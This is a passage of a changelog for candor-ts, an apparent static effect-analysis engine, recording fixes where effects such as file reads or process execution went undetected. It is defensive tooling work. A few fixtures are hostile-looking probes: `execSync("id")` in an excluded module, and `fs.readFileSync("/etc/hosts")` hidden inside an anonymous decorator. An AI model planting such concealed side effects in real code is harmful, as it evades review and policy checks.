  `Unknown` unconditionally, so this shape cannot read silently pure even where it is imprecise); zero
  existing entries changed. SEPARATELY EXAMINED, NOT FIXED: a DYNAMIC re-export loop
  (`Object.keys(x).forEach(k => exports[computed(k)] = x[k])`, the shape `tslib`/rollup's `__exportStar`
  generalizes into when the forwarded name is itself computed) — MEASURED to still read silently pure
  end-to-end (`deny Fs` exits 0 over a real `fs.writeFileSync`). This is not this fix's shape: the bound
  name is a runtime string no static per-statement matcher can read, so resolving it would be guessing,
  not analysis. It belongs to the `reflect:`/dynamic-key DISCLOSURE family (say "an export exists here
  candor cannot name"), not to alias resolution, and is filed as the fifth "neither voice fired" instance
  rather than attempted here.

- **⚠ a `.js` entry file's own co-located `.d.ts` shadowed CROSS-FILE calls into it, and the fallback
  was silence — the published npm tarball of a package under-reported against its own source.**
  MEASURED against got@15.1.0: `deny Rand` scanning the git-tag SOURCE (`source/`, `--policy`) exits 1
  with 17 violations, including `core.index.Request._beforeError` (fires on essentially every
  network-error/retry path) and the package's own public entry point; scanning the IDENTICAL release's
  COMPILED tarball (`dist/source`, `--allow-js`) at the same `analyzed.count: 334` exits 0, clean.
  ROOT CAUSE: npm ships `dist/foo.js` beside `dist/foo.d.ts`, and TypeScript's checker types every
  CROSS-FILE reference to `foo.js` through the co-located `.d.ts` — even when this scan is analysing
  `foo.js` itself as project source (a same-file reference, `this.method()`, is unaffected; only a call
  from a SIBLING module goes through the declaration file). `calculateRetryDelay({...})`, called from
  `core/index.ts`'s `_beforeError` (got's retry-jitter helper, `Math.random()` at
  `core/calculate-retry-delay.ts:38`), and `new RequestError(...)`/`new TimeoutError(...)` alike,
  resolved onto a node INSIDE `calculate-retry-delay.d.ts`/`errors.d.ts`. `declModule` was RIGHT to
  call that `.d.ts` foreign to `projectFiles` (the file walk deliberately excludes every `.d.ts`) — but
  nothing downstream was built for "foreign file that is secretly the scan's own code":
  `crossesPackageBoundary` is (correctly) false for it, so the cross-package arm's `blind`/
  `unanswerableKey` disclosures both declined to fire, on file identity they were never wrong about —
  and the call vanished, silently, on the exact gate got's own source correctly fails.
  FIX resolves rather than hedges: a cross-file call whose declaration lands in a `.d.ts` with a SIBLING
  implementation file this scan already analysed (`projectFiles`) now asks that sibling's OWN module
  symbol for the export matching the callee's name — not a cross-module import lookup, just a SourceFile
  already open in this program answering for itself — and redirects onto the real declaration, so every
  existing local-call arm (class-CHA fan-out, HOF flow, coercion desugars) runs unchanged. An ambiguous
  or unminted match still discloses `Unknown` rather than dropping. CONTROLS: TS-source scans are
  byte-identical to pre-fix (`cmp` against the pre-change binary's output over got's own source); a
  `.js` with no sibling `.d.ts` is byte-identical; an ordinary `@types/node` call (no sibling
  implementation in `projectFiles`) is byte-identical. Quantified across 14 published
  npm tarballs + 113 installed `node_modules` packages: 104 functions gained a previously-silent effect
  (52 an honest `Unknown` disclosure where the call used to vanish entirely, 52 a resolved real effect —
  spot-checked `date-fns`'s `isToday`/`endOfTomorrow` family (`Clock`, via a shared `constructNow`
  helper), `rimraf`'s `rimrafWindowsDir` (`Rand`, via `rimraf-move-remove.js`), and got's own retry path
  against every one confirmed TRUE). Also surfaced, as a side effect rather than this fix's target: a
  PRE-EXISTING, separate fabrication where a scanned package whose own name collides with a κ-curated
  network-client name (`got`, `chokidar`) had unresolved same-package constructions charged that
  package's whole-module effect wholesale onto its own pure internals (got's `isSameOrigin`/
  `usesUnixSocket`, chokidar's `FSWatcher` construction) — this fix's redirect removes it wherever the
  redirect resolves, but does not close the class for a case where the redirect still fails; filed as an
  open follow-on, not claimed closed here. Full test battery green.

- **⚠ `--dep-inits` silently dropped a call it could not join, turning a correctly-flagged blind spot
  into a clean pass — the exact cardinal sin the flag exists to shrink.** MEASURED on published
  0.33.0: `import * as tar from 'tar'; export function run() { return tar.create({file:'out.tar'},
  ['.']); }` under `deny Fs` discloses `invisible: ["tar"]` and `coverage.uncovered` without the flag
  (honest — the classifier doesn't cover `tar`); WITH `--dep-inits` — the flag whose whole point is to
  chain `tar`'s own scanned effects into the join — `app.run` vanished from `functions` entirely
  (`callgraph["app.run"]` read `[]`), `policy ✓` at exit 0, no `Unknown`, no `invisible`, no stderr hint.
  ROOT CAUSE: `tar.create` is typed `TarCommand<AsyncClass, SyncClass>`, an intersection of BARE call
  signatures (`{ (opt): T } & { (opt, entries): T } & …`) with no member name — `checker
  .getResolvedSignature` resolves to a `CallSignatureDeclaration` whose parent is a `TypeLiteral`, not a
  `PropertySignature`/`MethodSignature`. `unanswerableKey` (the one place SPEC §4's "no body could ever
  exist under this key" disclosure decides whether to fire) did not recognize this shape, so once
  `--dep-inits` marked `tar` as a chained/covered package the ledger's `invisible` hedge fell silent
  (correctly — the package IS covered) and the abstraction-disclosure arm ALSO stayed silent (incorrectly
  — it had no abstraction to name), leaving neither voice to speak: total silence instead of `Unknown`.
  Generalized the same fix to a bare `FunctionTypeNode` with no property/method parent — the shape a
  `.d.ts` emits for an ordinary `export const f: (x) => y = (x) => {...}` value-binding export (measured
  independently reproducible against `chownr`, unrelated to tar's specific intersection shape) — since
  the join two blocks up already builds no key for either shape (`nameDecl.name` is `undefined` on both
  node kinds) and no chained report, past or future, could ever answer one. `unanswerableKey` now returns
  the decl for both, so `discloseUnanswerableKey` fires its existing single disclosure path (`Unknown` +
  a best-effort `callback:`/`dispatch:` reason) instead of dropping the call. Three controls hold: a
  package `--dep-inits` already resolved via a plain named export keeps resolving, byte-identical;
  without `--dep-inits` the report is byte-identical to pre-fix; a package with no external deps at all
  is byte-identical on both paths. Full test battery green (1578 tests, probe, fuzz, self-gate, effect-set
  oracle). The directory-independent `"package"` field mentioned alongside this in the corpus round is
  the existing `path.basename(rootDir)`/`package.json` fallback, not a dep-init identity leak — confirmed
  by reproducing byte-identical `pkgName` behaviour with and without `--dep-inits` in a differently-named
  directory.

- **THE FUNNEL: the `.d.ts`-shadow and `--dep-inits` fixes above share one structure — two
  independently-correct checks each deferring, and the conjunction being silence — and it was the
  STRUCTURE that was unfixed, not just its two instances.** The external-declaration decision (chained
  dep hit → §5.1 manifest → κ-coverage ledger → `unanswerableKey` disclosure) was hand-rolled up to three
  times over: the CallExpression (CLASSIFY) arm, the desugared-declaration arm (`chargeExternalDecl`,
  coercion/HOF-ref sites), and the tagged-template arm. The first two had already drifted into needing
  the two fixes above; the third had NEVER grown the chained-dep-hit or `unanswerableKey` halves at all.
  Extracted the shared tail (manifest → ledger → disclosure) into one function, `disclosureTail`, that
  `chargeExternalDecl` and the CLASSIFY arm now both call — a pure refactor, proved byte-identical
  (`cmp`/sha256) across all 26 corpus targets (113 installed `node_modules` packages via 12 real import
  graphs + all 14 published tarballs) and against the `.d.ts`-shadow and `--dep-inits` regression
  fixtures, which stay fixed. Routed the tagged-template arm and one more newly-found instance — a
  reflective `depFn.call(this, x)`/`.apply(...)` onto an uncurated dependency's exported function, which
  was previously neither edged, κ-classified, nor disclosed — through the same funnel: MEASURED with two
  constructed fixtures (a dependency's opaque `.call()` invoke; a tagged SQL-style call resolving onto a
  chained-but-abstract dependency export) that each silently vanished from `functions` before this change
  and now disclose `invisible`/`Unknown` correctly. Neither shape occurs in the corpus above (both fixes
  are additive with zero corpus-visible effect there). ATTEMPTED AND REVERTED: a further generalization
  treating `crossesPackageBoundary`'s "no package.json found at all" reading as boundary-crossing (closing
  the same hole one level further out) fabricated a blind disclosure on this engine's own pinned CONTROL
  test — a single-file scan target's local sibling import has no package.json either, and is
  indistinguishable from a genuinely unowned file by this signal alone; left as a filed, un-closed
  finding rather than shipped. Full test battery green (1589 tests, mcp/lsp/watch, probe, fuzz,
  transitive-recall, self-gate, effect-set oracle).

- **`outOfScope`/`scannedUnder` were OMITTED, not `[]`, over a policy-scanned tree with no exclusions —
  collapsing "asked and clear" into "never asked".** MEASURED four-way: candor-java and candor-rust both
  emit `outOfScope: []` and `scannedUnder: {deny: […]}` whenever a policy is configured and honoured,
  independent of whether anything was excluded; candor-ts emitted neither key unless `excludedFiles.length`
  was non-zero, so a clean tree under `deny Exec` produced the SAME document a no-policy scan does — a
  false "nobody asked" over code that really was asked and answered clear. It failed CLOSED (an absent
  `scannedUnder` reads as the empty deny set, and no report has a `peeked: true` class to trigger the
  ⟨0.32⟩/⟨0.33⟩ rules), so no verdict certified wrongly, but it was still a false statement about what was
  asked — the ⟨0.26⟩ partial-manifest collapse this format exists to prevent. `scan.mjs`'s peek trigger no
  longer requires `excludedFiles.length`; only the subprocess spawn (nothing to gain from peeking an empty
  set) stays conditioned on it. No policy, or a policy the engine refuses, still leaves both keys ABSENT; a
  tree WITH exclusions is byte-identical to before (`cmp`-verified).

- **`candor_whatif` (MCP) and `candor.whatif` (LSP) had ZERO tests for the `ok`-withdrawal `ae70ce4`
  shipped.** That commit fixed `ok`-withdrawal on all three `whatif` surfaces (CLI, MCP, LSP) for the
  ⟨0.30⟩ `outOfScope`, ⟨0.32⟩ unread-class and ⟨0.33⟩ cross-policy causes in one change and added no
  coverage — conformance PART 70 pins the CLI only, and before this the CLI had accumulated all four
  incompleteness causes across four rungs while MCP and LSP carried none of them, not even the original
  ⟨0.21⟩ `unanalyzed` one. `test-mcp.mjs` and `test-lsp.mjs` now each pin all three later causes (plus
  both over-charge controls, both polarities) on a synthetic load/top report fixture reproducing PART
  70's own shape as raw report mutations — `reportCompleteness`/`mustHedge` (query-core.mjs) read the
  report's own `excluded`/`outOfScope`/`scannedUnder` keys, so a handwritten report exercises the same
  consumer path a real peek's output would. The LSP block is new territory, not a duplicate of the
  existing ⟨0.32⟩ LSP block: that one drives `textDocument/didOpen` and reads `diagnosticsFor`'s
  disclosure; nothing before this drove `workspace/executeCommand candor.whatif` and read its RESULT
  document for `ok`/`incomplete`. Falsified against `ae70ce4`'s parent commit on both files (RED on all
  three cause cells, controls unaffected) and restored (GREEN).

- **⚠ closes the follow-on this section's `.d.ts`-shadow entry filed open: a package whose own `name`
  collides with a whole-module κ rule had its OWN internal calls charged that rule's effect, for every
  call shape the shadow-redirect didn't reach.** `declModule` walks up to the nearest `package.json`
  when a declaration's file isn't in `projectFiles` and isn't under `node_modules/` — exactly a
  package's own `dist/*.js` + `dist/*.d.ts` — and that walk resolves to the SCANNED package's own name.
  A whole-module κ rule with a `null` member-regex (`got`, `pg`, `fs-extra`, `execa`, `dotenv`,
  `winston`, `bcrypt`, … one per §1 effect) then matches unconditionally. MEASURED, byte-identical
  source with only `package.json`'s `name` changed: `super(x)` into a same-package base class,
  `new ns.Ctor()`, `obj.method()`, and a bare call whose `.js` sibling isn't in `projectFiles` all read
  `Net`/`Db`/… under the colliding name and pure under a non-colliding one (`mypkg`); `gaxios` (a
  verb-scoped rule, no `null` member) never fired, isolating the mechanism to the null-member shape.
  ROOT CAUSE: a package is treated as an external dependency of itself. FIX attacks the root rather
  than the four shapes: `isOwnPackageDecl(decl)` asks whether the declaring file is OUR OWN package —
  `nearestPackageName` on the file, excluding anything under `node_modules/` outright so a genuine
  INSTALLED dependency of the same name is never suppressed — and gates every κ lookup on it (the
  (CLASSIFY) arm, the `new`-with-inherited-ctor re-key, the reflective `.call`/`.apply` arm, and the
  external tagged-template arm). `mod` is left exactly as `declModule` computed it; the existing
  `crossesPackageBoundary`-keyed κ-ledger already treats the file as ours, so refusing κ an answer is
  sufficient — no new disclosure, no rewritten module string. KEPT the ⟨0.33.0⟩ `.d.ts`-shadow redirect
  unchanged: it recovers a REAL resolved effect for the bare-identifier-with-sibling shape (the two solve
  different problems, fabrication vs. resolution), and this guard runs strictly after it, only where it
  declined or failed. CONTROLS: a genuine `node_modules` dependency (`got`/`glob`/`execa`) is unmoved,
  including the pathological case of a package literally NAMED `got` that also depends on the real
  npm `got` (the dependency call still reads `Net`, the self-collision call no longer does); `mypkg`
  stays pure; the ⟨0.33.0⟩ `.d.ts`-shadow gains (104 functions, e.g. date-fns's `Clock`, rimraf's
  `Rand`) are byte-identical on the 120-package corpus that measured them, except `got`/`ioredis`
  themselves — both real published packages whose own name collides with the Net/Db rule — which lose
  exactly the fabricated charge (a `Db`/`Net` tag) on every affected function while every other
  disclosure (`Unknown`, `Rand`, real `Net` from an actual socket call) is untouched.

- **R57: an ANONYMOUS decorator expression minted no unit at all, so a real effect in its body vanished
  with ZERO disclosure.** `@((_t, _k, _d) => { fs.readFileSync("/etc/hosts"); }) class Thing {}` —
  `deny Fs` read `policy ✓` at exit 0, `functions: []`. `enclosing()`'s Decorator-ancestor guard (added to
  keep a NAMED factory's own effects off the decorated declaration — `@Entity("users")`'s `Entity` is a
  FunctionDeclaration, minted and reported on ITS OWN, independent of this climb) stops the climb dead the
  moment it reaches ANY Decorator, with no distinction for the one case that has no other unit to fall
  back on: an anonymous function used directly AS the decorator. FIXED by minting a unit for exactly that
  shape in `localName` — before the climb ever reaches the Decorator guard, not by changing the guard —
  keyed by source position (`<decorator>@<offset>`, mirroring the `defineProperty` computed-key units)
  since two anonymous decorators in one file must not clobber each other's record. Two spellings covered,
  both measured against this repo's own `typescript` AST through however many `ParenthesizedExpression`
  wrappers surround them: the direct form (`@((_t,_k,_d) => {…})` — an arrow decorator MUST be
  parenthesized, `@x => y` does not parse as intended) and an immediately-invoked anonymous FACTORY
  (`@(function(_t,_k,_d){…})(arg)`, the callee position). A factory that RETURNS a nested anonymous
  closure (`@(() => (_t,_k,_d) => {…})()`) is deliberately NOT special-cased — the existing "closures fold
  to the nearest enclosing named unit" rule already lands it on the newly-minted factory unit and reports
  it there (verified; an attribution imprecision, not a vanish). MEASURED red→green: the fixture above now
  reports `<decorator>@29` with `Fs`, `deny Fs` exits 1. OVER-CHARGE CONTROL (must stay unmoved — this
  behaviour is deliberate and tested, `test.mjs` lines ~2611 and ~5102-5126): a NAMED factory
  (`@Entity("users")`, `Entity` declared locally with a body performing `Fs`) is BYTE-IDENTICAL before and
  after (`Entity`'s own unit still carries the charge; no `<decorator>` unit is minted for it; `<module>`
  still gains nothing from the decorator application, per the existing "load-time, factory owns it" test).
  Full suite green: lint, 126 unit tests, 1604 behavioral (`node test.mjs --parallel`, 8 new, pinned with
  their controls), 174 MCP, 101 LSP, 16 watch, fabrication probe (37 functions / 10 builtins), fuzz (25
  seeds), and the sensitivity battery (8/8) — all unaffected outside the 8 new checks. Quantified across the SAME
  corpora as the fix above it — 113 installed `node_modules` packages (`corpus1-ts`) and 14 published npm
  tarballs (`corpus2-ts`): every `functions[]` byte-identical (0 diffs; SHA-256-verified on corpus1's
  whole-tree scan). Caveat, stated plainly: neither corpus contains any real TypeScript decorator syntax
  (grepped — the corpus2 hits on `^\s*@\w` are all JSDoc `@default`/`@example` lines), so this is a clean
  NEGATIVE control (no regression to the general classifier) rather than evidence the fix fires on real
  code; the positive proof is the hand-built fixture plus method/parameter/multi-decorator variants (all
  verified, including that two anonymous decorators in one file mint two distinct, non-colliding units).
  **RESIDUAL, MEASURED AND NOT FIXED (rule 9 widening):** the SAME Decorator-ancestor guard also silently
  drops (a) a raw effect evaluated directly as a decorator/factory ARGUMENT
  (`@Named(fs.readFileSync(...).toString())`), (b) an anonymous closure or object-literal method nested
  inside a decorator's argument data (`@Named({ init(){ fs.readFileSync(...) } })`,
  `@Named(() => { fs.readFileSync(...) })`), and (c) a call through an EXTERNAL, uncovered-or-bodyless
  decorator reference (`@extFn("arg")` where `extFn` is `.d.ts`-only or from a package the classifier does
  not cover) — none of these have any OTHER unit to hang the disclosure on, so they read exactly like R57
  did: `policy ✓`, `functions: []`, confirmed by direct reproduction of each. NOT fixed here: every general
  (non-decorator) anonymous-callable shape checked for the same rule-9 inventory — anonymous class
  expressions, an IIFE in a property initializer, an anonymous callback to an unresolved function, a plain
  object-literal method, a getter/setter — already folds up to an enclosing named unit with an honest
  `Unknown` disclosure (never silent), so the vanish is SPECIFIC to the Decorator guard, not a general gap
  in closure attribution. A blanket fix (attribute anything the guard would otherwise drop to a synthetic
  per-decorator or `<module>` unit) was evaluated and rejected: `@Injectable()`/`@Entity()`/`@Get()`-style
  decorators from external packages are `.d.ts`-only from this scan's perspective in essentially all real
  framework code, so treating "bodyless external reference" as disclosure-worthy would mint a new report
  entry (or Unknown) for nearly every decorated declaration in any Angular/NestJS/TypeORM-shaped corpus —
  a corpus byte-identity break far worse than the gap it would close, for a shape this measurement never
  found actual `Fs`/`Exec`/`Net` payloads behind. Filed rather than forced, same as the family's
  `net-partner` disclosure attempt.

## [0.33.0] — 2026-08-26
- **The ⟨0.33⟩ absent-`scannedUnder` refusal is now pinned — nothing watched it before.** A report
  carrying a `peeked: true` class and NO `scannedUnder` key is the shape every pre-0.33 report has,
  so it is this rung's most-exercised path in the wild. The behaviour was already correct; the gap
  was that no test asserted it, and conformance PART 69 cannot — its corruption shapes all carry the
  key, and its skip probe reads an absent one as "this engine has not ported the rung". A regression
  would have been a silent fail-open. Falsified against a mutant before being trusted.

- **MIGRATION — ⟨0.33⟩ IS NOT ADDITIVE, and the cost is measured, not estimated.** If you gate a
  **STORED** report that a pre-0.33 engine produced — committed to a repo, cached between CI jobs, or
  published by a dependency and gated downstream — expect exit 2. Measured over **32 real third-party
  projects, 67 reports, 402 report×policy pairs, all four engines**, published **0.32.1** binaries as
  the producer against **0.33** HEAD as the consumer: **202 of the 265 pairs that pass today — 76.2% —
  flip to exit 2** with the policy unchanged. It is deterministic rather than statistical: a report
  carrying any `peeked: true` class refuses **202 of 202**, a report carrying none passes **63 of 63**,
  and **26 of the 32 projects** have at least one.

  **THE REMEDY: re-scan with a 0.33 engine under the SAME policy the gate applies** — not merely *a*
  policy, which is the loose reading this rung exists to close. It discharges the cost in full:
  **265 of 265** pairs green again, no residual tax and nothing to suppress. A pipeline that scans and
  gates in ONE run under ONE policy is **unaffected** — producer and consumer are the same run, so
  `P ⊆ P` holds by construction. Nor is legitimate narrowing over-charged: **62 pairs** whose
  producer's deny set genuinely covers the gate's took **0 refusals**, and over the full cross-policy
  sweep of **918 gates**, **529 refuse correctly and none fails open**.

  **The operators this hits are the ones who followed ⟨0.32⟩'s own remedy** — *scan with the policy* —
  because that is exactly what puts a `peeked: true` class into a report. They migrated one rung ago
  and are being asked to migrate again, for a hole that remedy did not close. The wording was the
  defect and the wording is the fix. It fails **CLOSED**.

- **⚠ `scannedUnder` — a peek answers only the question it was put (SPEC §2 ⟨0.33⟩).** `excluded[].peeked:
  true` was only ever true RELATIVE to the deny set the PRODUCER held (⟨0.29⟩ bounds the peek to effects
  policy DENIES), and the report never recorded what that set was — so `gate --report`/`candor_gate`/
  `fix-gate --strict`/`unverified --strict` gating a report with a DIFFERENT deny set got a definite
  answer to a question nobody asked. MEASURED on this engine at 0.32.1, a tree whose excluded `dist/`
  module runs `execSync("id")`: `candor-ts <tree> --policy 'deny Net' --out A` writes `peeked: true`
  beside `outOfScope: []` at exit 0; `--policy 'deny Exec'` over the same tree exits 2; `candor-ts-query
  gate --report A --policy 'deny Exec'` answered exit 0, no violations — the hole.
  PRODUCER: `scan.mjs` now records `scannedUnder: { deny: [<expanded rule>, …] }` beside `outOfScope`,
  under the identical emission rule (present iff a policy was configured and honoured), rendered through
  the SAME `ruleUpgrade` spelling already quoted back to an operator for the provable-purity upgrade, so
  the two cannot drift into two spellings of one rule.
  CONSUMER: `gate --report` (`loadGateReport`, read STRICTLY) and the advisory verbs (`reportCompleteness`
  → `reportUnaskedRules`, read leniently and fail-closed) refuse — `ok:false, incomplete:true`, exit 2 —
  when a peeked, non-`judgedElsewhere` class's report does not cover this run's own expanded deny rules,
  naming the unasked rules and pointing at THE SAME policy. An ABSENT `scannedUnder` is the EMPTY SET for
  this test, so a pre-⟨0.33⟩ report carrying `peeked: true` fails closed. Ported to the MCP `candor_gate`/
  `candor_unverified` tools and the LSP diagnostics server (`integrations/vscode` and the JetBrains
  plugin's shipped editor experience) — the same five routes ⟨0.30⟩/⟨0.32⟩ reached, off the identical
  reader in each case, so this cause cannot land at one and not its siblings a fourth time. `fix`/
  `whatif` are unchanged, matching their existing ⟨0.30⟩/⟨0.32⟩ exclusion (they do not answer `ok` over
  these two causes either — a pre-existing gap, not part of this rung).
  Four over-charge controls hold: the SAME policy scan-then-gate pipeline, a consumer's rules a strict
  SUBSET of the producer's, no peeked exclusions at all, and `pure` (an empty-effect-list deny rule)
  correctly refusing rather than comparing equal to an empty set. Conformance PART 69.

- **⟨0.24⟩ `whatif` answered `ok` where the gate refuses over the identical bytes — three causes, three
  surfaces (conformance PART 70).** `advisoryAnswer` has carried the ⟨0.30⟩ `outOfScope`, ⟨0.32⟩
  unread-class and ⟨0.33⟩ cross-policy parameters since the `fix-gate`/`unverified` rungs; the CLI's
  `whatif` call site never passed them, and neither the MCP `candor_whatif` tool nor the LSP
  `candor.whatif` editor command applied `advisoryAnswer` at all — the LSP command returned the raw core
  result unconditionally. So the ⟨0.24⟩ pessimism relation, which says an advisory verb may not be less
  pessimistic than the gate, was broken on this verb for three consecutive rungs, and the LSP is the
  third surface in a row this family's rungs have reached last. All three now read the same
  `reportCompleteness`/`advisoryAnswer` machinery, with `unread` gated on the caller's own `deny`/`pure`
  rules (`whatif`'s policy is OPTIONAL, unlike `fix-gate`'s and `unverified`'s, so a bare `whatif`
  passes `[]` — the structural carve-out `reportUnaskedRules` already takes for every no-policy caller).
  The EXIT is untouched: this verb has no `--strict`, §3.2 rules no exit for it, and inventing one is
  the failure the clause beside it exists to prevent. Byte-identical on a complete report and on the
  pre-existing `unanalyzed` cause, diffed against `9790ce3`'s `query.mjs`/`mcp.mjs`/`lsp.mjs`.

- **`diff` carried NO completeness reader at all, on the CLI *and* the MCP `candor_diff` tool.** It sat
  one case above `containment`'s `putAnswer(...)` and one below `gains`' prefixed spread, both fixed at
  ⟨0.28⟩/⟨0.32⟩ — the sibling verbs were touched and `diff` was not. MEASURED at HEAD 2026-08-26: a
  CURRENT report naming one `excluded[].peeked: false` class, diffed against a baseline, answered
  `{"changes":[…3 real gains…]}` at exit 1 with no caveat on the JSON channel, the human channel, or the
  MCP tool.
  `diff` rests on the SAME two reports `gains` does and fails the same two ways — an incomplete CURRENT
  means a real gained/lost effect can be MISSING from `changes` (the false all-clear this verb's own
  gained-effect exit exists to catch), an incomplete BASELINE means a change that was always there can
  read as newly appeared — so the fix reuses `gainsCompletenessFields`/`gainsCompleteness` VERBATIM
  (`incomplete`/`unanalyzed`/`judgedNothing`/`noManifest` for the CURRENT side, the same keys prefixed
  `baseline*` for the other) rather than mint a fourth spelling for a fourth shape. The prose arm
  withdraws "no effect changes vs the baseline ✓" under a hedge, the same way `gains` withdraws its own
  reassurance; the exit is untouched (a disclosure, not a verdict). `⟨0.33⟩`'s unasked-rules cause cannot
  fire here — `diff` takes no `--policy`, so its `reportCompleteness` call carries the default empty
  deny set, structurally a no-op. The LSP has no `diff`-shaped surface to carry the fix to. Byte-identical
  on an intact pair, on every channel.

- **The README/AGENTS/package.json spec-claim gate reads two spellings it could not see.** The claim
  grammar widened from `spec` + one to FOUR of `[-: "]` to one to EIGHT of `[-: "*)\]]`, which is what
  it takes to reach a version behind an ALIGNED envelope column (`"spec":    "0.32"`) or a markdown link
  (`[candor-spec](…) 0.32`). Both spellings were live in shipped documents in this family while every
  gate read clean over them. The floor is still read off `scan.mjs`, and the negative control now
  carries both new spellings, so a silent revert to the narrow form fails the control instead of
  quietly checking less.

- **The two `MEASURED at spec 0.32` notes carry the `, informative)` marker.** Both record a measurement
  taken at a floor that is now past — the census/skip-list divergence in `scan.mjs`, and the class read
  off the `new` expression rather than the resolved constructor. They are true statements about the past,
  and from 0.33 onward `release-preflight` [2] read them as a bump that missed two shipped-source
  literals. The family's marker for a deliberate historical note is `(spec X.Y, informative)`, the same
  one SPEC.md uses on its replaced-source-file example; applied to both, and to `test.mjs`'s copy of the
  first note so two spellings of one sentence cannot drift apart. Comment-only — no assertion, no fixture
  and no emitted value moves.

## [0.32.1] — 2026-08-25

- Build version → 0.32.1 (`package.json`); no analyzer change.

- **Family build bump — this engine is unchanged.** Floor stays 0.32; the CLI, the MCP tools and the LSP
  server answer exactly as they did at 0.32.0, so nothing here is ⚠ and no report bytes move. The patch
  belongs to candor-java, whose v0.32.0 native binaries were withheld by `native.yml`'s parity gate after
  the image answered `0 functions` over a tree the jar found 210 in. Reaching the rebuilt ones means
  moving `ENGINE_PIN`, which is one value for the entire family — `npx candor-ts@$ENGINE_PIN` included —
  so this package is republished at 0.32.1 to keep that resolvable. `scan.mjs`, `query.mjs`, `policy.mjs`
  and `lsp.mjs` are untouched, and the two IDE clients' `candorTsVersion` pins move with it.

## [0.32.0] — 2026-08-25

- **`callers`, `impact` and `path` carried NO completeness reader at all, on the CLI *and* on the AGENT
  channel — the SILENT half of the same class.** ⟨0.28⟩ widened SPEC §2's re-disclosure MUST to *"any
  verb whose output could be read as a NEGATIVE FINDING about the code — a verdict, an empty result set,
  or a zero count"*, enumerated six verbs, and skipped these three; the ⟨0.32⟩ unread-class cause then
  made the gap fire on nearly every no-policy report. MEASURED at HEAD over a report whose `excluded`
  names one class with `peeked: false` — what a single-file scan with unparsed `.js`/`.mjs` siblings
  publishes, and what a rust crate with one `tests/` dir publishes:

  ```
  callers a.wrapper --json  {"of":[…],"direct":["a.top"],"transitive":["a.top"]}  exit 0  no caveat
  impact  a.wrapper --json  {"fn":…,"affectedCount":1,"affected":["a.top"],…}     exit 0  no caveat
  path    a.top Fs  --json  {"effect":"Fs","fn":…,"path":[…3 steps…]}             exit 0  no caveat
  ```

  **AND THE SAME THREE TOOLS ANSWERED FLAT ON MCP.** Driven over this server's own stdio JSON-RPC
  transport, `candor_callers`, `candor_impact` and `candor_path` returned their answers with no hedge —
  the edit-time channel, where a consumer reading `affectedCount === 0` records "safe to change" and has
  no follow-up question available to it. The `withCompleteness` header claimed
  `candor_show`/`candor_impact` "already fail closed here on the fn-existence guard"; that was true of
  ONE cause and hid three tools, because the guard fires on a missing NAME and says nothing about a
  report that contains the name and declares part of the tree unread.

  Where `show`/`map` OVER-hedged (the caveat replaced the data, ruled the other way in the entry below),
  these three UNDER-hedged. **The remedy is the existing mechanism, not a fourth spelling:** all three
  documents have a FIXED key set at their root, so nothing nests and no reserved-key collision can arise
  — they take `putAnswer` on the CLI and `withCompleteness` on MCP, exactly as `where` does. Both of
  `callers`' answering arms are covered (including the `{}` effect-only fallback, the strongest
  determined negative the format has) and both of `path`'s, and the prose renderers withdraw their
  determined negatives under a hedge — *"nothing calls it"*, *"safe to change"*, *"does not perform"* —
  because leaving the calm sentence standing under the note MOVES the false all-clear rather than
  removing it.

  **The boundary does not move.** `gate`, and `unverified`/`fix-gate`/`whatif`/`fix` under `--strict`,
  answer `ok` and still REFUSE over these same bytes (⟨0.24⟩; conformance PARTs 62 and 67). Healthy
  output is byte-identical, diffed against the pre-change build on both channels.

- **`show` and `map` returned the WARNING INSTEAD OF THE ANSWER — the ⟨0.32⟩ descriptive hedge, ruled
  the other way and closed four-way.** ⟨0.28⟩ Rung A tells a verb *whose pinned shape cannot carry the
  caveat* to emit the CAVEAT DOCUMENT **instead of** its result document, and yesterday's rung armed
  that substitution on the unread-exclusion-class cause. MEASURED on a two-function crate with one
  `tests/` dir (`excluded: [{class: "non-library-target", peeked: false}]`), and reproduced in every
  engine that ships these verbs:

  ```
  show <fn> --json   ->  {"incomplete": true}      exit 0    the rows are GONE
  map       --json   ->  {"incomplete": true}      exit 0    the map is GONE
  ```

  That is approximately every no-policy scan of a crate with `tests/`, `benches/`, `examples/` or a
  `build.rs`, and of a single-file TS scan with unparsed siblings — and through candor-ts's MCP tools
  `candor_show`/`candor_map` handed the same document to an AGENT, on the edit-time channel that cannot
  ask a follow-up question.

  **RETURN THE DATA AND THE WARNING; DO NOT REPLACE THE DATA WITH THE WARNING.** Rung A's wording was
  written when the trigger was a manifest a scan had FAILED to produce — there was little result to
  lose. It is wrong once the trigger is ordinary: `show` and `map` are DESCRIPTIVE, they certify
  nothing, so there is no claim for a pessimism rule to protect and withholding the answer buys no
  soundness. The same codebase already answers this way one verb over — `gains --json` keeps its gained
  set and adds `incomplete: true` beside it — and the descriptive verbs are now consistent with it.

  **THE BOUNDARY IS WHETHER THE VERB ANSWERS `ok`, AND IT IS NOW STATED IN A COMMENT IN ALL FOUR
  ENGINES.** `gate`/`gate --report`, and `unverified`/`fix-gate`/`whatif`/`fix` under `--strict`, answer
  `ok`: they still REFUSE over these same bytes (exit 2, `ok` false on the gate and OMITTED on the
  advisory siblings), which ⟨0.24⟩ requires and conformance PARTs 62 and 67 pin. Getting the boundary
  wrong in that direction re-opens the cardinal sin, so the controls for it were written FIRST and
  confirmed green before anything moved.

  **THE SHAPE: THE RESULT NESTS, THE CAVEAT SITS AT THE ROOT.** `show` hedging is
  `{"functions": [ … ], "incomplete": true, …}`; `map` hedging is `{"modules": { … }, "incomplete":
  true, …}`. Every property Rung A cited for its own shape still holds — healthy output is untouched,
  the root type change stays LOUD (a consumer doing `for (const x of doc)` over `show` still gets a
  TypeError, not a silent zero-iteration loop), and no reserved-key convention is needed. Nesting
  `map`'s USER NAMESPACE one level down *removes* the collision the ruling deferred rather than
  re-opening it: a module literally named `incomplete` is a key of `modules`, the boolean is a key of
  the root, and neither can displace the other. Relative to the shape it replaces the change is purely
  ADDITIVE: a consumer that already handles today's hedge sees one more key.

  **CONTROLS, WRITTEN FIRST AND BOTH DIRECTIONS ASSERTED**, because the safe-looking empty value passes
  a presence check while deleting the feature: the certifying verbs still refuse over an unread class
  (exit 2, `ok` withheld); a report with nothing unread produces a document BYTE-IDENTICAL to the
  pre-change binary's on both verbs, measured by diff; the hedge still appears when it should; and the
  restored answer is asserted by ROW COUNT and NAME, not by key presence.

  **THE MCP HALF IS THE REASON THIS MATTERS MOST**, and it is fixed in the same change:
  `candor_show`/`candor_map` (mcp.mjs) take the same nesting, measured over the server's own stdio
